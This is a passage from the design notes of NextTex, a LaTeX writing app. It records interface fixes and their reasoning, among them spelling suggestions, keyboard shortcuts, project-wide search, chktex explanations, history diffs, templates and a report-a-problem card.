at the same 240 pixels in both, and the only change between the images was a
text selection, in both themes.

The visible divider is one pixel and what answers a press is a nine-pixel span
overhanging it, half into each neighbouring pane. The pane on one side is
CodeMirror, which paints its content in a later stacking context, so a press on
the overhanging half landed in the editor. The hit zone is lifted above it now,
and marked `select-none` for the other half of what those shots showed: with
the button down and the pointer travelling across a text layer, the browser
will still start a selection in whatever is under it unless told not to.

### Photographed at one and at two, used at one and a quarter

Every screen in this repository had been photographed at a device pixel ratio
of 1 or 2. A Windows laptop at 125 per cent scaling, which is the ordinary
default on a laptop of that class, renders at 1.25. The clarity work here is
specifically about whole-pixel alignment, gutters and hairlines, and a
fractional ratio is exactly where whole-pixel reasoning stops holding: a rule
that lands on a pixel boundary at 1 and at 2 lands between pixels at 1.25.

Both shot suites take the ratio from `NEXTTEX_SHOT_DPR` now and name the files
by it, so a sweep at 1.25 sits beside the sweep at 1 rather than overwriting
it.

### The front door, and the one line of it nobody could read

The sign-in page is server-rendered, because it has to draw before the bundle
is authorised, and it is written as a string. It had no `<html>` element at
all, so the browser synthesised one with no `lang` and a screen reader
announced the first page a new writer meets in whatever language their machine
happens to default to. `frontend/index.html` has carried `lang="en"` all along.

Its palette is a copy, written out by hand, because the built stylesheet's name
is content-hashed and this page has no way to look it up. The copy had drifted
in the way a copy does: the recovery command is `pre > code` on `--surround` at
twelve pixels, and `--ink-3` measures 4.16:1 there against the 4.5 that small
text needs. The app's own answer to that exact pairing was `.nx-on-surround`,
which stepped the dimmest ink up to `--ink-2` (gone since §44, when the last
small text left the surround), and it could not reach a page that cannot
import the stylesheet anyway. So the page carries `--ink-2` and uses it, and a
test now reads both of its `:root` blocks and asserts every value against
`styles.css`.

### The only control on the restart line did nothing

The line R-041 added says "Updated on disk to b998e19. Restart to run it", and
the control it carried was Reload, which is the right control for every other
state the update footer draws. On this one it is a dead end. The page comes
back from the same process, and `head` is read once when that process starts,
so the sentence that returns is byte for byte the one that was just read. The
laptop that found it pressed the button rather than only reading the source,
and photographed the before and the after as identical strings.

The control is a restart now: `POST /api/update/restart` leaves with the
supervisor's exit code, which is how the update path has always restarted, and
the page waits out the new process on the `boot` nonce exactly as it does after
an update. Where nothing would start NextTex again the route refuses with 409
and the footer draws no control at all, because there is nothing it could press
that would work; the sentence reads "Stop NextTex and start it again to run it"
instead. A button that does nothing is worse than no button, because the reader
who presses it learns nothing and concludes the state itself is wrong.

### git's own words, and the control they pushed off the strip

The unreachable-repository line puts the error git returned next to Try again,
and git's errors are paragraphs: a failed DNS lookup names the URL, the host
and the resolver. It wrapped to three rows and carried the control down and out
of the footer. The error is the least important thing on that line and the only
thing that can be any length, so it is what gives way: it truncates with the
full text on hover, the warning and the control keep their width, and the line
is one row whatever git said.

### History could answer one question and the other one had a route already

The panel answers "what did this file used to say". The other question a
writer has is "what did I change this afternoon", and the only way to ask it
was to open every file in turn and read each list. The route that answers it
across the project has existed the whole time, taking a limit and returning
every file's versions newest first, with no client wrapper and no caller.

Two questions, not two panels. The header carries the same two-way micro
toggle the preview footer uses for Scroll and Page, and the rows are the rows
that were already there: in the whole-project list each one also says which
file it belongs to, which is the only difference between the two shapes.
Choosing a row brings that file to the front and puts the panel back on This
file, because reading a version means being in the file it belongs to, and
from there the panel can answer everything else about it: restoring, naming,
downloading, comparing. The alternative was a second panel that could show a
version and do nothing with it.

The list is read on the way into the project view and again after a build,
which is the trigger the per-file list already uses: a build is the point at
which a session's typing has become versions.

Since the backlog run the list has a third shape of row. An edit made
outside NextTex while it is running, a `git pull`, another editor's save,
is a version now, and a pull touching forty files in one second would
have been forty rows saying the same thing. The versions one watcher tick
recorded share a stamp, the whole-project list folds them into one row,
the newest of them, that says "changed outside NextTex, 12 files" and
unfolds to name the files, and each name is the way into that file's own
list, where a version can be opened, named or restored. The folded row
itself offers neither naming nor comparing, because it stands for several
files and those verbs belong to one. A tick that touched one file is an
ordinary row.

### Every project anybody made was an article

`GET /api/templates` lists the directories under `nexttex/templates`, the
`POST /template` route takes the name of one, and `api.loadTemplate` has a
`name` parameter defaulting to `basic`. Both callers passed no name, the
listing route was never fetched, and there was one directory anyway. So the
whole mechanism existed and the answer to "what kind of document is this" was
always the same one.

There are four now: an article, a report in chapters, a talk and a letter.
They are named on screen by what they are rather than by what the directory is
called, because `beamer` is a word only a LaTeX writer knows and the people
this chooser is for are the ones who may not. A template the server lists and
this list does not name falls back to its own name, so an install carrying a
template of its own is offered it rather than hidden.

The chooser is on the create row, and it is hidden when there is only one
template, which is what an install with its templates trimmed looks like: a
control that asks a question with a single answer is worse than no control.
The template is written before the project opens, so a writer arrives in a
document rather than in an empty one that fills in a moment later, and a
template that fails to write does not lose the project that was just made: the
message says which of the two happened and the project still opens.

The report is the one that is a different shape rather than a different
preamble. Its chapters are separate files, because NextTex builds the document
that owns the file being typed in rather than the whole project, and that is
what makes a long report editable at all.

The fifth, a job application (item 3.1b of the visual overhaul, 20
September), is the other shape: two documents rather than one. The writer
asked for a resume preset in the projects round and chose the bundle, which
is what their own application folders look like, a directory per listing
holding the resume, the cover letter and the posting's summary. So the
template is `resume.tex` on `article` (geometry, parskip, microtype,
enumitem and hyperref, four commands for the heading rule, an entry, a
paper and the itemised lines; no CV class, so it typesets on the TeX the
installer sets up like the others), `cover-letter.tex` on the letter
template's body addressed from the same name and contact line, and
`posting.md` with headings for the listing, what it asks for and the notes
kept per listing; no bibliography and no figures folder, because neither
belongs in an application. There is no `main.tex`: the resume is the lead
document, the one on the strip when the project opens, and the letter is a
document of its own that opening it pulls forward, which the two-document
rule already handles. The New button's folder is made in the template's
shape, so the blank `main.tex`, the empty `references.bib` and `figures/`
that every document-shaped project starts with are not written beside a
resume. The chooser lists the five in the order the direction page draws
them, the article first and the application last, rather than the
directories' alphabet.

Section 107 replaced this row of buttons with one chosen block and a
browser, when the templates grew to eighteen.

### One item on the menu, and it was the wrong one for the common case

An underlined word offered "Add to the dictionary" and nothing else. That is
the right answer for a surname, an acronym or a variable name, and the wrong
one for a typo, and a typo is what most underlines are. The one outcome nobody
wants from that menu is a typo added to the dictionary, which is what the menu
made easiest.

Up to four suggestions sit above it now, nearest first, worked out by edit
distance against the word list that is already loaded: the ninety-eight
kilobyte chunk is fetched the first time checking is switched on, so a
suggestion costs a few hundred set lookups rather than a download. Distance two
is searched only when distance one comes up short, because the work grows as
the square and this runs while a menu is opening. A suggestion arrives with the
shape of the word it replaces, so a sentence-initial `Recieve` is offered as
`Receive` rather than as something the writer then has to fix by hand. Edit
distance and not phonetics: a soundalike index would catch `fizix` and this
does not, but the mistakes people make while typing are transpositions,
doubled letters and dropped letters, and those are all one edit away.

A word that is nothing like anything in the list gets no suggestions, and then
the menu is exactly what it was, which is the case that item was written for.

The other half is the way back. `DELETE /dictionary` and its client wrapper
both existed and nothing called either, so a word added by a slip of the hand
was added for the life of the project: the underline was gone and there was no
way to ask for it back. The words are listed under the spelling switch in the
settings sheet, each with a way to forget it, and the list is absent entirely
until there is something in it, because an empty list under a switch is a
permanent reminder of a feature nobody has used yet in a sheet whose job is to
be quiet.

The editor holds the accepted list and the settings sheet edits it, and they
are in different trees, so the store carries a stamp that both watch. Without
it, forgetting a word left the underline off until the tab was reloaded, which
reads as the control not working.

### The panel that exists to make git reachable was hiding half of it

A project with no repository was shown one card, offering to back it up to
GitHub. A project with a repository and no remote was shown the same card. Two
different situations with one answer, and the answer was the one that needs an
account and a network, so the local half of version control was reachable only
from a terminal: the panel whose whole job is to put git in front of a writer
was the thing keeping it away.

The card asks the question the project is actually in. With no repository it
leads with "Keep versions here", which is one call to a route that has taken
`init` the whole time, and offers GitHub second and quietly. With a repository
and no remote it is the card it always was. The wording follows: git keeping a
record of the project as a whole is worth saying next to the per-file history
NextTex already keeps, because a writer who has one may not see why they want
the other.

### The number somebody emptying something actually wants

Emptying a file's version history said "Deleted 7 versions". The route answers
with the bytes it freed as well, and the interface dropped that half. A count
of versions says nothing about whether the thing was worth doing, which is the
question somebody clearing space is asking, so it says "Deleted 7 versions,
freeing 240 KB".

The other end of the same question is what it is holding before anybody
decides. `/history/size` had a client wrapper and no caller since it was
written; the figure sits in the history panel's header. Both go through one
formatter, moved out of the history panel where it was the only copy, because
two formatters eventually round the same number two ways on one screen.

### Two things the README promises without an agent, that only the agent could do

The README calls working with no agent "a real option, not a degraded one",
and then describes two things that were agent tools and nothing else. Adding
an entry by DOI went through the resolve route, which needs an unidentified
PDF from a folder scan to hang the DOI on, so a writer who simply had a DOI in
front of them had to acquire a paper first. Re-checking a bibliography against
the publishers was called from the agent's tool and from nowhere in the
interface at all. Both of the functions underneath were written and tested.

They are in the Papers section now, which is also why that section appears for
a project with a bibliography rather than only for one where a folder has been
read: a `.bib` file is a thing with two things to do to it, and the panel that
is about bibliographies was absent from every project that had not imported
one.

The DOI box reports what arrived, with the title, author and year, rather than
only that something did. The whole argument of this feature is that the entry
comes from the publisher and not from a model, and a writer can only act on
that if they can see what came back and compare it against the page in front
of them.

### Five keys for five things a mouse was the only way to do

The app's global keys were `Cmd-B`, `Cmd-S`, `Cmd-Enter`, `Cmd-Alt-A`,
`Cmd-Alt-P` and Escape, and the room left over was `Cmd-Alt` with anything
else, which is where these go. `Cmd-W`, `Cmd-T` and the numbers belong to the
browser and cannot be taken, and Cmd-Alt-Shift-T is what a browser uses for
its own reopen, which is the association worth borrowing rather than avoiding.

`Cmd-Alt-O` puts the caret in the file tree's filter row, unfolding the rail
if it is folded. Every piece of a quick-open was already built and none of
them had a key: the filter row, the search behind it, and Enter opening the
first match. The input claims the focus itself when it arrives rather than
being focused on a timer, because the shortcut also unfolds the rail and the
tree is unmounted while the rail is folded, so the element to focus may not
exist yet and the one that does may be thrown away a moment later.

`Cmd-Alt-[` and `Cmd-Alt-]` walk the tab strip, wrapping at both ends,
because the strip is a ring in the way a writer uses it: two or three files,
gone round and round. Stopping at the end would make the second press of a
repeated key do nothing, which reads as the key having failed. `Cmd-Alt-W`
closes the tab in front and `Cmd-Alt-Shift-T` brings back the last one closed,
capped at twenty, from a list `afterClosing` has always returned and both of
its callers threw away.

These two were the arrows first, and the arrows do not reach the browser on
either desktop this app is used on: GNOME binds `Ctrl-Alt-Left` and
`Ctrl-Alt-Right` to switching workspace and takes them before any window sees
them, and a Mac browser uses `Cmd-Alt-Left` and `Cmd-Alt-Right` for its own
previous and next tab. A headless browser has neither a window manager nor a
menu bar, so the browser test passed while the keys did nothing on the machine
the app runs on. The brackets are free on both, and `Cmd-[` and `Cmd-]` are
already back and forward in a browser, so the direction reads the same way
with Alt added. The lesson is the one the `Cmd-Alt-A` note above records and
this pass did not apply: a global shortcut has to be tried on a real desktop,
because the only thing a passing browser test proves about one is that the
page would have handled it.

`F8` and `Shift-F8` step through the errors, in the drawer's own order, and
open the drawer if it is shut: stepping to an error the writer cannot see is a
jump with no explanation beside it. The selection moved into the store for
this, because the key works from anywhere and the drawer is not always the
thing holding the keyboard.

### Everything else the error drawer would not do

A message could not be copied, though the one thing a writer does with an
error NextTex cannot explain is take it somewhere else. It was selectable text
inside a button, so selecting it opened the row and jumped the editor. There
is a Copy beside Fix, writing `file:line: message`.

A project previewing several documents had every document's diagnostics in one
flat list with nothing saying which was which. The store now tags each row with
the document whose build produced it, and the drawer offers a filter, but only
where it is a question: one previewed document is the ordinary case and a
filter with one option is furniture.

And the raw log was unreachable from the app entirely. `build/` is excluded
from the file tree, deliberately, so there was no route and no way to open the
file even though `.log` is a text kind the editor would draw. Section 7 of this
document rejects a bottom console with Problems, Output and Terminal tabs; the
log opens inside the diagnostic row it belongs to, in the place a few lines of
context already went, which is what keeping it reachable looks like without
one. The route reads the last two megabytes, because a run with a package
looping writes tens of them and the interesting part is the end.

### The two things a LaTeX writer types most did not close themselves

`closeBrackets()` was installed with its default set, `( [ { ' "`, which is a
sensible answer for a programming language and leaves out the character a
LaTeX writer types most after a letter. The set comes from the language's own
data rather than from the extension's options, so the answer belongs on the
language, which is also why there is now one `stex` instance rather than two: a
second `StreamLanguage.define(stex)` would be a different language and would
not carry it.

A `\begin{figure}` typed by hand never produced its `\end{figure}`. That
happened only when the completion list was used, which is the case where the
writer already knew the environment's name and needed the help least. Enter at
the end of a `\begin` line writes the block and leaves the caret on the line
between, indented to match, which is where they were going to type anyway.

Whether to write it is decided by counting `\begin{x}` against `\end{x}` in the
whole document. A rule that looked only below the caret cannot tell an unclosed
block from a closed one whose `\end` belongs to a block further up, and both of
those happen constantly while somebody writes a nested list. Counting rather
than parsing: an `\end` inside a comment or a verbatim block is miscounted, and
the cost of that is one closing line the writer deletes, against parsing the
buffer on every press of Enter. The count is asked for only once the line has
been recognised as opening a block, because reading the buffer out as a string
is a copy of the file and almost every Enter is pressed on a line that opens
nothing.

Pairing the dollar had one case it got wrong, which is the case a pairing rule
always gets wrong: `closeBrackets` decides by the character after the caret,
and after a price at the end of a sentence there is nothing there, so `\$100
in all.` came out with a stray closer on the end of it. A dollar with an odd
number of backslashes in front of it is a currency sign and is inserted plain;
`\\$x$` is a line break followed by real maths and still pairs, which is why
the run is counted rather than the one character read.

### A page number is the one coordinate a long document has

Next page, previous page and the arrow keys were all gated on the page mode,
so a reader in the scrolling one had no way to reach page 74 of a thesis
except by dragging, and the readout was never an input in either. Which mode
somebody is reading in has nothing to do with whether they can name a page.
The steppers and a number box are in the footer in both modes now, and in
scroll mode naming a page scrolls its container to the top of the view rather
than setting a state of its own: the scroll handler then works out which page
that is, so there is one answer to "which page is this" instead of two that
can disagree.

The zoom is remembered beside the mode, which has been remembered all along. A
reader who works at 140 percent because of their eyes or their screen was
setting it again every session.

And the footer has a Save, for the page that is already rendered and already
on disk. The only other way to it is the header's download menu, whose PDF
item forces a full server rebuild first, which is a wait for a file the reader
is looking at. It drops at narrow widths like everything else on that strip,
because it is a 26px band and a second line of it is clipped by definition.

### A word count that says what it counted

Two scopes, and the two a writer asks about most are neither of them: how long
is this selection, and how long is the section I am in. The scope was also
plain `useState`, so somebody who counts their chapter chose it again every
session.

Four scopes now, cycled by the same click, remembered between sessions, and
the strip says which one it is showing rather than leaving the number to be
interpreted. Selection is offered only when there is one, because a scope that
counts nothing is a stop on the cycle that reads as the control being broken.

They are all counted by texcount, over a range of lines the server slices out,
rather than by a regular expression in the browser. That was the tempting
version and it is wrong: counting a `.tex` file with a regular expression
counts control sequences and maths as prose, which is the reason texcount is
here at all, and a second counter disagreeing with the first by a few percent
on the same prose leaves the writer with no way to tell which number is the
one their supervisor will get. The slice is written into the build directory,
which is already out of the tree, the watcher and every walk, so a temporary
file there cannot appear in front of anybody, and it is removed whether the
count succeeded or not.

Going through a subprocess is what makes the count's dependencies matter. The
section and selection spans are computed from the outline, the cursor line,
the line count and the selection, and putting those four in the effect's
dependencies ran texcount on every arrow key, in every scope, including the
two that have no span to compute. What the count depends on is the span, so
the span is computed once and memoised and the effect depends on its two
numbers: a document count now asks the server exactly when the document is
built, and a section count when the caret crosses a heading. A selection is
written to the store as it is dragged, which is right for everything else in
the strip and would be a subprocess per frame here, so that one scope waits
400 ms for the drag to settle, the same pause the cursor sync uses.

### Find in one file, and find in all of them

The editor has had CodeMirror's find and replace since the first week, and it
searches the file in front of you. There was nothing at all across the
project, so renaming a label or swapping `\cite` for `\citep` meant opening
every chapter and pressing Ctrl-F in each of them, and the writer's own memory
of which chapters they had done was the only record of progress.

`Cmd-Shift-F` is the same question asked of every file, which is the
convention every editor with both has settled on, and it opens a panel in the
rail under Files. Under Files rather than in a window of its own, because it
answers the same question the filter row above it answers and answers it about
the contents rather than the names, and because a modal find panel over the
document hides the thing being searched.

Results are grouped by file, not listed flat. The question a writer asks of a
project search is "which files" at least as often as "which lines", and forty
hits in one file listed flat answers neither. Each row carries the line
number, the line, and the match marked in it with the same colour the editor's
own find uses: two searches in one app that highlight differently read as two
features.

The search runs over what the editor has, not only over what is on disk. The
projection to disk is on a debounce, so a search that read files alone would
not find the sentence typed a moment ago, and a search that cannot find what
is on screen reads as broken rather than as stale. The documents that are open
are the ones somebody is typing in, so those are taken live and everything
else comes off disk.

Replacing everywhere is behind a confirmation, and the confirmation says where
the work goes if it was a mistake: each file that changes keeps a version in
its history. That is the whole undo. A replace across a thesis is the one edit
Mod-Z cannot take back, because the change is in twelve files and eleven of
them are not open, so the sentence has to be in front of the writer at the
moment they decide rather than in a document they would have to go and find.

Two things about the query are worth writing down. A plain query is taken
literally, so `eq.flux` does not match `eq:flux`: a full stop is the commonest
character in prose and a writer who has not asked for a pattern has not asked
for one. And the replacement is inserted as it was typed rather than read for
escapes, because a LaTeX writer's replacement is mostly backslashes, and
`re.sub` handed `\citep` as a replacement string raises "bad escape". With
the pattern switch on, `\1` means the first group again, which is what was
asked for.

### The three commands that hold a thesis together, and where they went

A long document is a graph: `\ref` points at a `\label` in another chapter,
`\input` points at a file, `\cite` points at an entry in a bibliography. None
of the three went anywhere. Finding what `\ref{eq:flux}` pointed at meant
remembering which chapter held the equation and searching that chapter for the
label, and checking a citation meant opening the `.bib` and reading it.

The project's symbol table has known where every label, every `.tex` and every
bibliography entry lives since the completion list was built on it, and the
completion list was the only thing that read it. So this is a second reader
rather than a new mechanism.

Hover says where a reference goes: the file and the line for a `\ref`, the
resolved filename for an `\input`, and the author, year and title for a
`\cite`. It reuses the box the equation preview draws in, because the two
never overlap: a `\ref` is never inside an equation. Ctrl-click, or Cmd-click
on a Mac, follows it. The hover carries that sentence as well as the answer,
because a modifier-click is not a gesture anybody finds by looking at a screen
and the hover is the only place it can be mentioned at the moment somebody
would use it.

A citation is deliberately hover-only. It names a paper, not a place in this
project, so there is nothing to open and offering the gesture would be a
promise the app cannot keep. A `\ref` whose label does not exist is the other
side of the same rule: the click is swallowed rather than falling through to
whatever a plain click would have done, because a click aimed at a reference
that quietly does something else reads as the editor misbehaving, and the
hover has already said the label is missing.

The command families are spelled out rather than matched by prefix. `\cite`,
`\citep`, `\parencite` and a dozen more are citations; `\citation` is not,
and `\reflectbox` is not a reference, and both of those match a prefix rule.
`\cite[p. 3]{alpha,beta}` is read past its optional argument and answers for
whichever of its two keys the pointer is on.

### chktex was the one thing in the drawer still speaking TeX

The error drawer's whole argument is that a writer should not have to read
TeX's own diagnostics, and every LaTeX error in it comes with a title, a
sentence saying what actually went wrong, and what to type instead. chktex's
warnings sat in the same list saying things like "Interword spacing (`\ ')
should perhaps be used", which is correct, and useless to somebody who has
never heard of interword spacing. The route was already parsing the warning
number chktex prints and throwing it away.

Twenty-three warnings have English now, which is every one the probe corpus
could provoke under the settings this project uses; about a dozen numbers
were never provoked and may be reachable with input nobody tried. Each explanation says what the
reader will see on the page, because that is the part a writer can judge: not
"intersentence spacing should perhaps be used" but "a sentence ending in a
capital runs into the next one, because TeX read the full stop as an
abbreviation".

The risk in a table keyed on another tool's numbers is that one number is
wrong and the drawer then explains, confidently, a warning the writer is not
looking at. So every rule carries the fragment of LaTeX that produces it, and
the test runs chktex over all twenty-three and asserts each number comes back.
A chktex that renumbers its warnings fails the suite. The same test reads the
muted list out of `.chktexrc` and refuses an explanation for anything muted,
and checks that nothing the triggers fire is left without one.

### The page could be selected and never searched

The text layer that makes a page selectable has carried every word on it since
the preview was built, and there was no way to ask it anything: reading a
two-hundred-page thesis for one sentence meant scrolling. `Cmd-F` with the
preview holding the keyboard, which it does after a click on a page, opens a
find bar above it. In the editor the same key is the editor's own find, which
searches the source and stays exactly what it was.

The bar is above the page rather than in the footer. The editor's own find sits
at the top of its pane, so the two match, and the footer is a 26px strip that
already drops controls at three widths and could not have held an input at any
of them. It is unmounted when closed, so nothing is drawn for a reader who
never uses it.

The text is extracted once per build and kept. A walk of a three-hundred-page
document's text content is a few hundred milliseconds once, and would be that
per keystroke without the cache. Matching is plain and case-insensitive,
because the project search and the editor's find both are by default, and
three finds in one app that disagree about what a query means read as three
features. The current match takes the editor's selected-match colour and the
page scrolls to it; a match that straddles two of pdf.js's text items, where a
line breaks mid-word or the font changes, is counted and scrolled to but has no
single span to mark, which is accepted rather than worked around.

### "See what changed" showed the name of what changed

*Since 3.12.0 the drawer also reads history; see section 70. Reading
is not one of the four commands, because it changes nothing.*

"See what changed" has been one of the four git buttons since the README named
them, and what it showed was a status letter and a path. In the history, "Show
what's gone" shades, in place, the lines an old version had that the file no
longer does, and that is a real diff and a deliberate design, recorded above:
marked in the paragraph it happened to rather than shown in a pane. What it
could never show was what arrived, and two versions could not be compared with
each other at all.

The patch is the other reading of the same comparison, and it is drawn the way
the agent's edit chip has always drawn one: a monospace block, additions
washed with the ok colour and removals with the error colour, capped and
scrolling. That renderer is now one component rather than three, because
three renderers of the same text would be three slightly different colours for
"added". Its one piece of arithmetic, where the hunks start, had been a fixed
count of header lines, which is right for what `jsdiff` writes and wrong for
what git writes, so it looks for the first `@@` instead and keeps a patch with
no hunk whole, since "Binary files differ" is one line and should be read.

In the git panel the chevron beside a changed file opens its patch, and the
row itself still opens the file; the patch is fetched when the chevron opens
rather than for every row when the panel draws, because a `git diff` per file
after every build is not a cost a list most people only read should pay. The
diff is taken against the last commit rather than against the index, because
the panel has no notion of the index and a writer who has never typed `git
add` should not be shown an empty patch for a file the panel itself says is
modified; a file git has never seen gets a patch built here, every line an
addition, which is what it is.

In the history, "Show what changed" sits beside "Show what's gone" on the
banner and draws the patch from the version on screen to the file as it
stands, under the banner. "Compare", on any other version of the same file
while one is on screen, draws the patch between the two, older on the left
whichever was clicked, so a patch always reads forwards in time. The shading
stays: reading a change in place and reading a diff are different acts, and
the banner now offers both.

*Revised in the visual overhaul, 19 September 2026.* The two are one control
now. The banner is a 32 px strip in the pen wash for Claude's version and the
hint wash for a person's, with the time, who, the reason, and at the right
"What changed", "Restore this" and "Back to now" as the kit's inline buttons,
as the direction page draws it. "What changed" turns on both the shading in
the editor and the patch under the banner, and "Hide what changed" turns both
off: they answer one question, and two buttons for it were one more thing to
hold in mind. Compare on another row still draws the patch between two
versions. `toggle-patch` stays on the one control.

### The last fifty conversations were kept, and none of them could be reached

"New conversation" has always filed the old one away under a timestamp rather
than deleting it, because the transcript is the record of what an assistant
did to somebody's dissertation. The server kept the last fifty, returned each
one's name, and the browser threw the name away; no route listed them, so a
past conversation was reachable only by finding the file on disk.

A clock beside "New conversation" opens the list, newest first, each titled
with the first thing the writer asked, because fifty timestamps is not a list
anybody can choose from. Opening one draws it in the panel, read-only, and
Back returns to the live conversation exactly as it was: the store's own
conversation is never touched.

Read-only is drawn with its own renderers, and that is the whole design
decision. An edit chip in the live panel has an Undo that writes to a file,
and a permission card has Allow and Deny that answer an id the agent is
waiting on. A conversation from last week has neither an agent waiting nor a
file in the state it was in, so every control on it would be a promise the
app cannot keep. What is shown is what was said and what was done: the prose,
a line per tool call, a line per edit with its counts, a line per card with
how it was answered.

Section 128 adds what a conversation as a whole can do: Continue, Rename
and Delete. The rows inside one stay a record.

A very long past conversation shows its end, through the same tail the live
transcript is read through. That is a limit, and it is written here rather
than fixed, because the case is a conversation longer than four megabytes of
record and the fix is a paging route nobody has needed.

### The git panel's buttons did not fit, and the panel could not be put away

The card offering to keep versions of a project put three buttons in one
row: "Keep versions here", "Back up to GitHub instead" and "Not now". The
rail is 240px wide by default and drags down to 180, the row did not wrap
and the labels were not told not to, so each folded inside its own fixed
height box and the card showed the top half of every word. The third
button was a different size and weight from the other two as well, so the
row read as three separate decisions rather than one.

Two rows now, and the two typographies the panel already had: the primary
is full width, as "Commit and push" is, and the second row holds the quiet
controls in the idiom of the footer's own "Back up" and "Pull". "Instead"
goes; the position under the primary says it. Every button in the card
and in the wizard is nowrap, so a label can never again fold inside a box
that cannot grow, and a test seeds the rail at its 180px minimum and
checks that every label in both cards and the wizard occupies one line.

The panel was also the one thing in the rail that could not fold, and the
first-run card is the tallest thing the rail holds. It has the 26px header
the other panels have, with the count of changed files where Files and
Sections carry their counts, and the open state is held by the app so that
it is remembered per project alongside the rest. Open is the default, so
the first thing a new project shows is the offer to keep versions; what is
stored is merged over the default key by key, so a rail remembered from
before the panel could fold comes back with it open rather than silently
closed.

With a header over it, the empty state had to be looked at. The footer has
had a way back to the GitHub wizard since "Not now" was found to have no
later, but the footer only draws for a project that has a repository, so
on a project without one the dismissal was permanent: the route to init was
gone for the life of the project short of clearing the browser's storage.
That state now draws one quiet line with the two controls the card
offered.

## 31. Report a problem, at the foot of the project list

The projects screen's footer carried the update affordance and nothing
else, and the README's advice to somebody with a problem was to send the
last block of `update.log`. That asked a writer to find a file, read it for
the access token it might contain, and describe by hand which commit they
were on, which tools the install had found and what the server had logged.
Every one of those would otherwise have come back as a question on the
issue.

**Where it sits.** A `quiet t-micro` control reading *Report a problem*,
after a hairline, on every quiet line the footer draws: up to date, an
update waiting, the docs-only line, the unrestarted line, the unchecked
line, the resting line, and the line a folder that is not a checkout gets
(which used to draw nothing at all). It is also on the error card, since
"could not reach the repository" is a moment to report from. It is never
on the update card or the progress card: while an update runs there is
nothing to report yet, and a failed update has its own card with the log in
it. The footer's first draft put it only on the resting line, which is
reached only after an unasked check fails, so a healthy install would never
have seen it.

**What a press does.** It asks `POST /api/report` for the text, with the
interface's own record of its last errors and the browser's user agent, and
tries the clipboard while the click is still warm; then it draws a card.
The card says one of two sentences, *The report is on your clipboard.* or
*Copy the report, then open the issue.*, and offers **Open a new issue**, a
link to the form on GitHub with the platform, service, Python and commit
pair already filled in; **Copy**, on its own press; **Show the report**;
and **Close**.

**Why a card rather than a page that opens itself.** Two browsers decide
it. A `window.open` after the fetch has returned is a popup with no click
behind it, which Safari and Firefox block, and a clipboard write after an
`await` is refused in Safari; a link is never blocked and a Copy button on
its own gesture is honoured everywhere. Chrome allows the write within the
moment of the click, so there one press does everything. The other reason
is the rule the whole thing turns on: the writer sees the report before it
goes anywhere. The card says in one line what the text holds and asks them
to read it, because it names their machine, and the text is behind a toggle
because eighty lines of log on the first screen of a session is not what
anybody came for.

**What the page records.** Nothing on the client side recorded anything
before this. `errors.ts` keeps a ring of twenty: uncaught errors and
unhandled rejections from the window, what the error boundary catches, and
every answer of 500 or worse from the server, whose message carries the
eight-hex reference the server logged under. That reference is the join
between what the writer saw and the line the report quotes from the log.
Nothing here calls `preventDefault`, so the console still shows all of it.

## 32. Six things the writer asked for in one message

A batch rather than a review: the spelling menu on light pages, inverse
search on headings, column selection, the tab strips and their shortcuts,
an emphasis setting, and Tab for completions. Each subsection records what
was observed, what the cause was, and what was decided against.

### Tab takes the completion

The completion keymap binds Enter alone. A writer whose hands know Tab
from every other editor pressed it with the list open and got two spaces
in front of the half-typed command, list still showing. `acceptCompletion`
is now bound to Tab ahead of `indentWithTab`; it returns false when no
list is open or nothing in it is selected, so a Tab typed anywhere else
still indents. Nothing about Enter changed.

One thing the test had to learn: CodeMirror refuses to accept a list
younger than 75 ms, and that clock restarts each time the list is refilled,
which the last keystroke's query does after the list is already on screen.
A person is slower than that. The test waits, with the reason beside it,
because nothing in the DOM says the clock has run.

### Emphasis is the other half of highlighting

The writer asked for bolding to be its own setting, so that highlighting is
two controls: colour (subtle or colour) and weight (bold commands or plain).
Every command weight in the pane already resolved through one variable,
`--nx-weight-strong`, derived on `.cm-editor` from the prose weight and the
page's lift, so plain is one override on the editor host's class,
`--nx-weight-strong: var(--nx-weight)`, and no second set of rules. The
subtle look has the same shape, an absence rather than a reproduction.

What plain could not be is only an absence. In the subtle look weight was
the one thing telling `\section` from a word, and in the colour look it was
what `\textbf`, `\label`, `\centering` and every other command outside the
five families still had. So the writer's second instruction, that a plain
command outside the families needs a fallback colour, is what makes the
setting usable rather than a way to make the source unreadable. The colour
is `--syn-command`, a low-chroma slate at the families' lightness on each
palette: quiet enough to say "a command" and never "which kind", which is
what a sixth hue would have said. `contrast.test.ts` holds it to the same
4:1 floor against the page and the same fourteen L* from the prose as the
families, and deliberately *below* their chroma floor, because low chroma is
the point, with a floor of its own so it does not become a grey that reads
as a disabled word. The HighlightStyle's keyword colour became a variable
with the ink as its fallback so the pane can hand it that colour; the
family rules still win over it for the five families because they colour
the inner span.

The browser tests measure the innermost span, which is a detail worth
writing down: a family mark and the token inside it are two nested spans
over the same characters, and the weight and colour that show are the inner
one's, so a computed style read off the mark says nothing.

### The spelling menu is furniture after all

§28 recorded, under "One thing looking found and left alone", that the
spelling menu and the selection verb row were the two things floating over
the page that deliberately followed the page: a dark card dropped on a lit
page would read as a hole punched in it. The writer's report was the
opposite, and it was about every light ground at once: the menu blended
into the page, the hovered and focused row could not be seen, the text
read faint, and it did not look like the app's other menus. On a white
page the argument had inverted itself. `--surface-2` is one step from the
paper there, so the pale card was the hole, and a menu that is the only
pale card in an app whose every other menu is dark furniture reads as
unfinished rather than as considered.

Both cards are furniture now, with the downloads menu's recipe. Three
things came with the change (the first of which the visual overhaul has
since undone with the furniture itself: a card over the editor now takes
the shell's palette through the kit's `nx-theme-light` or `nx-theme-dark`
class, which reaches the same case by a different route):

- **The furniture selector is the bare class.** It was keyed on the light
  root, `:root[data-theme="light"] .nx-furniture`, and that missed one
  case: a card inside an editor host carrying `.nx-theme-light` under a
  dark root, a white page in a dark shell. The root did not match, the
  host's class won, and the menu came out pale on pale. Under a dark root
  the bare class changes nothing. `contrast.test.ts` measures the block by
  its selectors, so the list there moved with it.
- **The current row paints itself.** The first item is focused by script
  the moment the menu opens, after a mouse gesture, and no browser paints
  that as visible focus. So the row is lit on `:focus` rather than only
  `:focus-visible`, in `--hint-wash`, the wash the completion list already
  uses for the same reason. There is no `:hover` beside it: the pointer
  moves the same focus, so hover and the keyboard row are one highlight,
  which they were not the moment the menu opened under a pointer resting
  on its second row. Only a pointer that moved, because Chrome replays a
  move at the resting position after layout settles.
- **It opens upwards at the foot of the pane.** The host clips, and a menu
  opened on the last visible line put its one useful item below the pane.
  Measured after mount rather than guessed.

Three bugs the browser tests turned up while they were being written, all
